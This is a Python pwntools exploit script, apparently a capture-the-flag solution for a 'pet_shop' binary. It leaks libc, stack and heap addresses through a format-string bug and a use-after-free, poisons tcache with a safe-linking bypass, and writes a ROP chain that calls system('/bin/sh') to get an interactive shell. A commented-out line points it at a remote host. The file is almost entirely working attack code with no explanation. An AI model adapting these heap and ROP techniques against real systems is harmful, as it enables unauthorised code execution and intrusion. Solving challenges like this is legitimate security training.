from pwn import *

exe = ELF("pet_shop_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.39.so")

context.binary = exe

p = process('./pet_shop_patched')
# p = remote('62.171.183.36', 30014)

def buy(idx):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'> ', str(idx).encode())

def sell(idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'> ', str(idx).encode())

def edit(idx, name, description):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'> ', str(idx).encode())
    p.sendafter(b'> ', name)
    p.sendafter(b'> ', description)

buy(0)

edit(0, b'%13$p', b'A' * 8)

p.recvuntil(b'Your pet name changed to:')
leak_libc = int(p.recv(14), 16)
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a1ca
log.success(f'Libc Base : {hex(libc.address)}')

edit(0, b'%8$p', b'A' * 8)

p.recvuntil(b'Your pet name changed to:')
rbp = int(p.recv(14), 16)
log.success(f'RBP : {hex(rbp)}')

sell(0)

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'> ', b'0')

p.recvuntil(b'Current pet name: ')
leak_heap = u64(p.recv(5) + b'\x00\x00\x00')
heap = leak_heap << 12
log.success(f'Heap : {hex(heap)}')

p.sendafter(b'> ', b'A')
p.sendafter(b'> ', b'B')

buy(0)
buy(1)

sell(1)
sell(0)

target = ( rbp - 0x10 ) ^ ( heap >> 12 )
edit(0, p64(target), b'B')

buy(1)
buy(0)

payload = b'A' * 6
payload += p64(0xdeadbeef)
payload += p64(libc.address + 0x993d5)
payload += p64(next(libc.search(b"/bin/sh\x00")))
payload += p64(libc.address + 0x2882f)
payload += p64(libc.symbols['system'])

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'> ', b'0')
p.sendafter(b'> ', b'A')
p.sendafter(b'> ', payload)

p.sendlineafter(b'> ', b'4')

p.interactive()